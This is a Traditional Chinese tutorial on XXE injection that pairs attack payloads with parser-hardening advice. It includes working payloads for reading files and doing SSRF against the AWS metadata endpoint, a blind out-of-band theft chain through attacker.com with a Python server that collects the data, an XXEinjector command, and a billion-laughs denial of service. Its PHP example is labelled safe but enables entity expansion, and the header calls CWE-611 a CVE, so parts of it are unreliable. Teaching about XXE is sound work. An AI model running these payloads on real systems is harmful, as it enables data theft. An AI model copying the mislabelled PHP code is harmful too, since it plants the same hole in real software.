# XXE 外部實體注入完整指南

> **OWASP A05:2021 - Security Misconfiguration**  
> **最後更新**: 2026-07-26  
> **風險等級**: 🔴 CRITICAL  
> **CVE**: CWE-611

---

## 核心概念

**XXE（XML External Entity Injection）** 是一種針對解析 XML 輸入的應用程式的攻擊。當 XML 解析器被配置為允許外部實體引用時，攻擊者可以利用此功能讀取伺服器上的任意文件、執行 SSRF 攻擊，甚至在某些情況下執行遠端代碼。

### XML 實體基礎

```xml
<!-- 內部實體 -->
<!DOCTYPE foo [
  <!ENTITY name "John">
]>
<root>&name;</root>
<!-- 輸出: John -->

<!-- 外部實體（危險！） -->
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>
<!-- 輸出: /etc/passwd 的內容 -->
```

---

## 攻擊類型

### 1. 讀取本地文件

```xml
<!-- 讀取 /etc/passwd -->
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root><data>&xxe;</data></root>

<!-- 讀取 Windows 文件 -->
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini">
]>
<root><data>&xxe;</data></root>

<!-- 讀取應用程式配置 -->
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///var/www/html/config.php">
]>
<root><data>&xxe;</data></root>
```

### 2. SSRF 攻擊

```xml
<!-- 探測內網服務 -->
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://192.168.1.1:8080/admin">
]>
<root><data>&xxe;</data></root>

<!-- 竊取 AWS Metadata -->
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">
]>
<root><data>&xxe;</data></root>
```

### 3. Blind XXE（帶外數據提取）

當應用程式不直接回傳 XML 解析結果時，使用帶外通道提取數據。

**攻擊者伺服器上的 DTD 文件** (`http://attacker.com/evil.dtd`):
```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://attacker.com/?data=%file;'>">
%eval;
%exfil;
```

**攻擊 Payload**:
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % dtd SYSTEM "http://attacker.com/evil.dtd">
  %dtd;
]>
<root><data>test</data></root>
```

**接收數據的伺服器**:
```python
from http.server import HTTPServer, BaseHTTPRequestHandler
from urllib.parse import urlparse, parse_qs

class ExfilHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        parsed = urlparse(self.path)
        params = parse_qs(parsed.query)
        
        if 'data' in params:
            print(f"[+] 竊取到的數據:\n{params['data'][0]}")
        
        self.send_response(200)
        self.end_headers()

HTTPServer(('0.0.0.0', 80), ExfilHandler).serve_forever()
```

### 4. 基於 PHP Wrapper 的 XXE

```xml
<!-- 使用 PHP filter 讀取 PHP 源碼（Base64 編碼） -->
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/var/www/html/config.php">
]>
<root><data>&xxe;</data></root>
```

### 5. 拒絕服務 (Billion Laughs Attack)

```xml
<!-- 指數級實體展開，耗盡記憶體 -->
<?xml version="1.0"?>
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
  <!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">
  <!ENTITY lol5 "&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;">
  <!ENTITY lol6 "&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;">
  <!ENTITY lol7 "&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;">
  <!ENTITY lol8 "&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;">
  <!ENTITY lol9 "&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;">
]>
<lolz>&lol9;</lolz>
```

---

## 查找方法

### 手動查找

```bash
# 1. 尋找接受 XML 的端點
Content-Type: application/xml
Content-Type: text/xml
Content-Type: application/soap+xml

# 2. 尋找可能解析 XML 的功能
- 文件上傳（DOCX, XLSX, SVG, XML）
- SOAP API
- RSS/Atom Feed 解析
- 配置文件上傳

# 3. 基礎測試 Payload
<?xml version="1.0"?>
<!DOCTYPE test [<!ENTITY xxe "test">]>
<root>&xxe;</root>
```

### 自動化工具

```bash
# Nuclei XXE 模板
nuclei -u https://target.com -t vulnerabilities/xxe/

# XXEinjector
ruby XXEinjector.rb --host=attacker.com --httpport=80 --file=request.txt --path=/etc/passwd

# Burp Suite Active Scan
# 在 Burp 中啟用 Active Scan，自動測試 XXE
```

---

## 防禦措施

### 1. 禁用外部實體（各語言實作）

**Python (lxml)**:
```python
from lxml import etree

# ❌ 不安全
parser = etree.XMLParser()
tree = etree.parse(xml_file, parser)

# ✅ 安全
parser = etree.XMLParser(
    resolve_entities=False,
    no_network=True,
    load_dtd=False
)
tree = etree.parse(xml_file, parser)
```

**Java**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();

// 禁用所有外部實體
dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
dbf.setFeature("http://xml.org/sax/features/external-general-entities", false);
dbf.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
dbf.setFeature("http://apache.org/xml/features/nonvalidating/load-external-dtd", false);
dbf.setXIncludeAware(false);
dbf.setExpandEntityReferences(false);
```

**PHP**:
```php
// ✅ 安全的 XML 解析
libxml_disable_entity_loader(true);

$doc = new DOMDocument();
$doc->loadXML($xml, LIBXML_NOENT | LIBXML_DTDLOAD);

// 或使用 SimpleXML
$xml = simplexml_load_string($data, 'SimpleXMLElement', LIBXML_NOENT);
```

**Node.js**:
```javascript
const { XMLParser } = require('fast-xml-parser');

// ✅ 安全配置
const parser = new XMLParser({
    processEntities: false,
    allowBooleanAttributes: false
});

const result = parser.parse(xmlData);
```

### 2. 使用 JSON 替代 XML

```python
# 如果不需要 XML 的特性，改用 JSON
import json

# ❌ 接受 XML
@app.route('/api/data', methods=['POST'])
def process_xml():
    xml_data = request.data
    tree = ET.fromstring(xml_data)  # 危險！

# ✅ 改用 JSON
@app.route('/api/data', methods=['POST'])
def process_json():
    json_data = request.get_json()  # 安全
    return jsonify(json_data)
```

### 3. 輸入驗證

```python
import re

def validate_xml(xml_string):
    """驗證 XML 不包含危險實體"""
    
    # 檢測外部實體聲明
    dangerous_patterns = [
        r'<!ENTITY\s+\w+\s+SYSTEM',
        r'<!ENTITY\s+%\s+\w+\s+SYSTEM',
        r'<!DOCTYPE',
        r'SYSTEM\s+["\']',
        r'PUBLIC\s+["\']'
    ]
    
    for pattern in dangerous_patterns:
        if re.search(pattern, xml_string, re.IGNORECASE):
            raise ValueError(f"危險的 XML 內容被拒絕: {pattern}")
    
    return xml_string
```

---

## 📚 參考資源

- [OWASP XXE Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html)
- [PortSwigger XXE](https://portswigger.net/web-security/xxe)
- [PayloadsAllTheThings XXE](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XXE%20Injection)
